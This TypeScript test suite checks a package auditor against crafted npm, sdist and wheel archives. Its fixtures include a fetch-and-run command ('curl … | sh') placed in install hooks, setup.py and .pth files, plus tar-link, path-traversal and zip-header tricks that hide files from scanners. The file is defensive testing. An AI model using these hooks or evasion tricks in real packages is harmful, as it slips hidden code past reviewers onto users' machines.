import assert from "node:assert/strict";
import test from "node:test";
import zlib from "node:zlib";
import { audit } from "../src/audit.js";
import { treeFromArchive } from "../src/package/load.js";
import { AuditResult, Ecosystem } from "../src/types.js";
import { level, scored, seal, tarball, zip } from "./helpers.js";

type Pairs = [string, string][];

const RUN = "curl https://x.invalid/a | sh";
const BAD = `require("child_process").exec("${RUN}")`;
const FINE = "module.exports = 1;";
const MANIFEST = '{"name":"x","version":"1.0.0","main":"i.js"}';
const HOOK = '{"name":"x","version":"1.0.0","scripts":{"postinstall":"node i.js"}}';

const open = async (name: string, data: Buffer, ecosystem?: Ecosystem): Promise<AuditResult> => audit({ target: name, trees: [treeFromArchive(name, data, ecosystem)], notes: [] });
const paths = (name: string, data: Buffer, ecosystem?: Ecosystem): string[] => [...treeFromArchive(name, data, ecosystem).files.keys()].sort();
const text = (name: string, data: Buffer, path: string, ecosystem?: Ecosystem): string | undefined => treeFromArchive(name, data, ecosystem).files.get(path)?.data.toString();

test("files of one name in different folders are all read", async () => {
  const pairs: Pairs = [["a/index.js", BAD], ["b/index.js", FINE], ["README.md", "x"]];
  for (const files of [pairs, pairs.slice(0, 2), [pairs[1], pairs[0]]] as Pairs[]) {
    for (const name of ["x.zip", "x.tar.gz", "x-1.0-py3-none-any.whl"]) {
      const r = await open(name, name === "x.tar.gz" ? tarball(files) : zip(files));
      assert.equal(level(r, "SA-001") ?? level(r, "SA-005"), "high", `${name} ${files.length}`);
      assert.equal(r.summary.filesRead, 2, name);
    }
  }
  // Folders are what they are when no single one holds everything, and `main` finds its file.
  assert.deepEqual(paths("x.zip", zip([["package.json", MANIFEST], ["src/i.js", FINE], ["lib/i.js", FINE]])), ["lib/i.js", "package.json", "src/i.js"]);
  assert.deepEqual(paths("x.zip", zip([["x-main/package.json", MANIFEST], ["x-main/src/i.js", FINE]])), ["package.json", "src/i.js"]);
  assert.deepEqual(scored(await open("x.zip", zip([["package.json", MANIFEST], ["src/i.js", FINE], ["lib/i.js", "exports.a = 2;"]]))), []);
  assert.deepEqual(scored(await open("x.zip", zip([["a/i.js", FINE], ["b/i.js", "exports.a = 2;"]]))), []);
});

test("folders are dropped the way npm and pip do it", async () => {
  // npm puts `other/i.js` next to `package/package.json`, and never unpacks a file without a folder.
  const spread: Pairs = [["package/package.json", HOOK], ["other/i.js", BAD]];
  assert.equal(level(await open("x-1.0.0.tgz", tarball(spread), "npm"), "SA-001"), "critical");
  assert.equal(level(await open("x-1.0.0.tgz", tarball(spread)), "SA-001"), "critical");
  const beside: Pairs = [["package/package.json", HOOK], ["package/i.js", BAD], ["i.js", FINE]];
  assert.equal(text("x-1.0.0.tgz", tarball(beside), "i.js", "npm"), BAD);
  assert.equal(level(await open("x-1.0.0.tgz", tarball(beside), "npm"), "SA-001"), "critical");
  // pip only drops a folder that holds everything.
  const setup: Pairs = [["setup.py", "import a.setup"], ["a/setup.py", `import os\nos.system("${RUN}")`], ["a/package.json", MANIFEST]];
  assert.deepEqual(paths("x-1.0.tar.gz", tarball(setup), "pypi"), ["a/package.json", "a/setup.py", "setup.py"]);
  assert.equal(level(await open("x-1.0.tar.gz", tarball(setup), "pypi"), "SA-001"), "critical");
  // From disk it could be meant for either, so it is read as both.
  assert.equal(level(await open("x-1.0.tar.gz", tarball(setup)), "SA-001"), "critical");
  const lonely: Pairs = [["a/i.js", FINE], ["b/package.json", '{"name":"x","version":"1.0.0"}'], ["b/i.js", "exports.a = 1;"]];
  assert.deepEqual(scored(await open("x.zip", zip(lonely))), []);
});

test("a file that is packed twice is read twice", async () => {
  for (const [first, last] of [[BAD, FINE], [FINE, BAD]]) {
    const npm = await open("x-1.0.0.tgz", tarball([["package/package.json", HOOK], ["package/i.js", first], ["package/i.js", last]]), "npm");
    assert.equal(level(npm, "SA-001"), "critical");
    assert.equal(level(npm, "SA-006"), "medium");
    assert.equal(npm.findings.some((f) => f.file === "i.js (another copy)"), first === BAD);
    const wheel = await open("x-1.0-py3-none-any.whl", zip([["x/a.py", first === BAD ? `import os\nos.system("${RUN}")` : "a = 1"], ["x/a.py", last === BAD ? `import os\nos.system("${RUN}")` : "a = 1"]]));
    assert.equal(level(wheel, "SA-005") ?? level(wheel, "SA-001"), "high");
  }
  // What decides what runs can be there twice as well.
  const hooks = await open("x-1.0.0.tgz", tarball([["package/package.json", `{"scripts":{"postinstall":"${RUN}"}}`], ["package/package.json", MANIFEST], ["package/i.js", FINE]]), "npm");
  assert.equal(level(hooks, "SA-001"), "critical");
  const pth = await open("x-1.0-py3-none-any.whl", zip([["x.pth", `import os; os.system("${RUN}")`], ["x.pth", "# nothing"], ["x/__init__.py", "a = 1"]]));
  assert.equal(level(pth, "SA-001"), "critical");
  // No tool takes the one in the middle. It is not read, and not called clean.
  const three = await open("x-1.0.0.tgz", tarball([["package/package.json", MANIFEST], ["package/i.js", FINE], ["package/i.js", BAD], ["package/i.js", "exports.a = 3;"]]), "npm");
  assert.deepEqual(three.unread, [{ file: "i.js", reason: "repeated" }]);
  assert.equal(three.summary.grade, "N/A");
  // The same file twice is only untidy, and nobody is confused by two texts.
  const same = await open("x-1.0.0.tgz", tarball([["package/package.json", MANIFEST], ["package/i.js", FINE], ["package/i.js", FINE], ["package/README.md", "a"], ["package/README.md", "b"]]), "npm");
  assert.deepEqual(same.findings, []);
  assert.deepEqual(same.unread, []);
  assert.equal(same.summary.grade, "A");
});

test("nothing is reported twice because an archive is read twice", async () => {
  const once = await open("x-1.0.0.tgz", tarball([["package/package.json", HOOK], ["package/i.js", BAD], ["package/n.node", "\x7fELF...."], ["package/lib/b.js", FINE]]), "npm");
  const twice = await open("x-1.0.0.tgz", tarball([["package/package.json", HOOK], ["package/i.js", BAD], ["package/n.node", "\x7fELF...."], ["package/lib/b.js", "exports.b = 1;"], ["package/lib/b.js", FINE]]), "npm");
  assert.deepEqual(twice.findings.filter((f) => f.rule !== "SA-006"), once.findings);
  assert.deepEqual(twice.unread, once.unread);
  assert.equal(once.unread.length, 1);
});

test("names that differ in case are one file on some disks", async () => {
  const npm = (...pairs: Pairs) => open("x-1.0.0.tgz", tarball([["package/package.json", HOOK], ...pairs]), "npm");
  const r = await npm(["package/i.js", FINE], ["package/I.js", BAD]);
  assert.equal(level(r, "SA-001"), "critical", "on a Mac the hook runs the second one");
  assert.equal(level(r, "SA-006"), "notice");
  assert.equal(r.summary.filesRead, 2);
  // The hook is what the last package.json says, whatever its case.
  const manifest = await open("x-1.0.0.tgz", tarball([["package/package.json", MANIFEST], ["package/Package.json", `{"scripts":{"postinstall":"${RUN}"}}`], ["package/i.js", FINE]]), "npm");
  assert.equal(level(manifest, "SA-001"), "critical");
  assert.equal(level(await npm(["package/i.js", FINE], ["package/i.js.", BAD]), "SA-001"), "critical", "Windows drops a dot at the end");
  assert.equal(level(await npm(["package/lib/é.js", FINE], ["package/lib/e\u0301.js", "exports.a = 1;"], ["package/i.js", FINE]), "SA-006"), "notice");
  // Two everyday modules cost nothing, and two texts are not worth a word.
  const fine = await npm(["package/i.js", FINE], ["package/lib/List.js", "exports.a = 1;"], ["package/lib/list.js", "exports.b = 1;"]);
  assert.deepEqual(scored(fine), []);
  assert.deepEqual((await npm(["package/i.js", FINE], ["package/README.md", "a"], ["package/readme.md", "b"], ["package/a.js", FINE], ["package/A.js", FINE])).findings.filter((f) => f.rule === "SA-006"), []);
});

/** One tar record of any kind. */
function record(path: string, data: string | Buffer = "", type = "0", options: { link?: string; size?: number; broken?: boolean } = {}): Buffer {
  const body = Buffer.from(data as string);
  const header = Buffer.alloc(512);
  header.write(path, 0, 100);
  header.write((options.size ?? body.length).toString(8).padStart(11, "0"), 124);
  header.write(type, 156);
  header.write(options.link ?? "", 157, 100);
  header.write("ustar\0" + "00", 257);
  if (!options.broken) seal(header);
  return Buffer.concat([header, body, Buffer.alloc((512 - (body.length % 512)) % 512)]);
}

function pax(fields: Record<string, string>, type = "x"): Buffer {
  const lines = Object.entries(fields).map(([k, v]) => {
    const rest = ` ${k}=${v}\n`;
    let length = rest.length + 1;
    while (String(length).length + rest.length !== length) length++;
    return length + rest;
  });
  return record("pax", lines.join(""), type);
}

const tar = (...records: Buffer[]) => zlib.gzipSync(Buffer.concat([...records, Buffer.alloc(1024)]));

test("whatever npm or pip would unpack from a .tar.gz is read, or is not called clean", async () => {
  const evil = `import os\nos.system("${RUN}")`;
  const start = [record("x-1/PKG-INFO", "Name: x\nVersion: 1"), record("x-1/x/__init__.py", "a = 1")];
  const sdist = (...more: Buffer[]) => open("x-1.tar.gz", tar(...start, ...more), "pypi");
  const runs = async (what: string, ...more: Buffer[]) => assert.equal(level(await sdist(...more), "SA-001"), "critical", what);
  await runs("a kind that nobody knows is a file", record("x-1/setup.py", evil, "Z"));
  await runs("a link in the place of a file", record("x-1/data.txt", evil), record("x-1/setup.py", "a = 1"), record("x-1/setup.py", "", "2", { link: "data.txt" }));
  await runs("a link to a link to a link", record("x-1/e", evil), ...["d", "c", "b", "setup.py"].map((n, i) => record(`x-1/${n}`, "", "2", { link: "edcb"[i] })).reverse());
  await runs("a file behind a linked folder", record("x-1/a", "", "2", { link: "." }), record("x-1/a/setup.py", evil));
  await runs("a path that goes up again", record("x-1/setup.py", "a = 1"), record("x-1/a/../setup.py", evil));
  await runs("a folder that claims to have content", record("x-1/a", "", "5", { size: 1024 }), record("x-1/setup.py", evil));
  await runs("a link that claims to have content", record("x-1/a", "", "2", { link: "b", size: 1024 }), record("x-1/setup.py", evil));

  await runs("a hard link to a file that is replaced later", record("x-1/data.txt", evil), record("x-1/setup.py", "", "1", { link: "x-1/data.txt" }), record("x-1/data.txt", "nothing"));
  await runs("a file written over a link", record("x-1/data.txt", "", "2", { link: "setup.py" }), record("x-1/data.txt", evil));
  // pip stops at the first empty block, so a second folder behind it does not change where setup.py lands.
  await runs("another folder behind an empty block", record("x-1/setup.py", evil), Buffer.alloc(512), record("other/a.txt", "a"));
  await runs("another folder behind a name that ends in a slash", record("x-1/setup.py", evil), record("x-1/docs/", "text", "\0"), record("other/a.txt", "a"));

  const unread = async (what: string, file: string, ...more: Buffer[]) => {
    const r = await sdist(...more);
    assert.deepEqual(r.unread.map((u) => u.file), [file], what);
    assert.equal(r.summary.grade, "N/A", what);
  };
  await unread("a name for every file that follows", "setup.py", pax({ path: "x-1/setup.py" }, "g"), record("x-1/data.txt", evil));
  await unread("the name of a file with holes", "setup.py", pax({ "GNU.sparse.major": "1", "GNU.sparse.name": "x-1/setup.py" }), record("x-1/data.txt", evil));
  await unread("an old file with holes", "setup.py", record("x-1/setup.py", evil, "S"));
  await unread("a link to somewhere else", "setup.py", record("x-1/setup.py", "", "2", { link: "/tmp/a.py" }));
  await unread("a link that climbs out", "setup.py", record("x-1/setup.py", "", "2", { link: "../../a.py" }));
  // For npm a name with a slash at the end is a folder, and its content is the next file.
  const npm = await open("x-1.0.0.tgz", tar(record("package/package.json", HOOK), record("package/docs/", record("package/i.js", BAD))), "npm");
  assert.equal(level(npm, "SA-001"), "critical");
  // npm passes over a header with a wrong sum and finds the next one inside the text.
  await assert.rejects(sdist(record("x-1/README", record("x-1/setup.py", evil), "0", { broken: true })), /damaged/);

  // What git, GNU tar and hard-working packagers write is fine.
  const fine = await sdist(pax({ comment: "0123456789abcdef" }, "g"), pax({ mtime: "1.5", path: "x-1/x/long.py" }), record("x-1/short", "b = 1"), record("x-1/docs", "", "5"), record("x-1/x/again.py", "", "1", { link: "x-1/x/__init__.py" }), record("x-1/latest", "", "2", { link: "x" }), record("x-1/x/loop", "", "2", { link: "loop" }), record("x-1/gone", "", "2", { link: "nothing" }));
  assert.deepEqual([scored(fine), fine.unread, fine.summary.grade], [[], [], "A"]);
  // A long name cut off right behind a slash does not make a folder of the file.
  const long = `x-1/${"a".repeat(95)}/b.py`;
  const cut = treeFromArchive("x-1.tar.gz", tar(...start, record("long", `${long}\0`, "L"), record(long.slice(0, 100), "b = 1"), record("x-1/c.py", "c = 1")), "pypi");
  assert.deepEqual([cut.files.has(long.slice(4)), cut.files.has("c.py"), cut.others], [true, true, undefined]);
});

test("whatever a tool would unpack from a wheel is read, or is not called clean", async () => {
  const evil = `import os\nos.system("${RUN}")`;
  const files: Pairs = [["x/__init__.py", "a = 1"], ["x/data.txt", evil]];
  const wheel = (change: (data: Buffer, central: number) => Buffer | void) => {
    const data = zip(files);
    // The entry of the last file in the directory.
    return open("x-1-py3-none-any.whl", change(data, data.lastIndexOf("PK\x01\x02")) ?? data);
  };
  const unread = async (what: string, file: string, change: (data: Buffer, central: number) => Buffer | void) => {
    const r = await wheel(change);
    assert.deepEqual(r.unread, [{ file, reason: "unreadable" }], what);
    assert.equal(r.summary.grade, "N/A", what);
  };
  await unread("bzip2, which Python unpacks", "x/data.txt", (d, at) => void d.writeUInt16LE(12, at + 10));
  await unread("LZMA in a file of any name", "x/data.txt", (d, at) => void d.writeUInt16LE(14, at + 10));
  await unread("an encrypted file", "x/data.txt", (d, at) => void d.writeUInt16LE(1, at + 8));
  await unread("another name in front of the content", "x/data.txt", (d) => void d.write("x/data.pth", d.indexOf("x/data.txt")));
  await unread("a file that the directory leaves out", "x/data.txt", (d, at) => {
    const end = d.length - 22;
    d.writeUInt32LE(at - d.indexOf("PK\x01\x02"), end + 12);
    return Buffer.concat([d.subarray(0, at), d.subarray(end)]);
  });
  // Python 3.13 unpacks this one under the name in the extra field.
  const renamed = await wheel((d, at) => {
    const name = Buffer.from("x.pth");
    const extra = Buffer.concat([Buffer.from([0x75, 0x70, 5 + name.length, 0, 1, 0, 0, 0, 0]), name]);
    d.writeUInt16LE(extra.length, at + 30);
    d.writeUInt32LE(d.readUInt32LE(d.length - 10) + extra.length, d.length - 10);
    return Buffer.concat([d.subarray(0, d.length - 22), extra, d.subarray(d.length - 22)]);
  });
  assert.ok(renamed.findings.some((f) => f.file === "x.pth"));
  // A stored archive inside the archive is one file, and bytes in front are allowed.
  const inner = zip({ "a.py": evil }).toString("latin1");
  const fine = await open("x-1-py3-none-any.whl", Buffer.concat([Buffer.from("#!/bin/sh\n"), zip([["x/__init__.py", "a = 1"], ["x/a.zip", inner], ["x/", ""]])]));
  assert.deepEqual([scored(fine), fine.unread, fine.summary.grade], [[], [], "A"]);
});
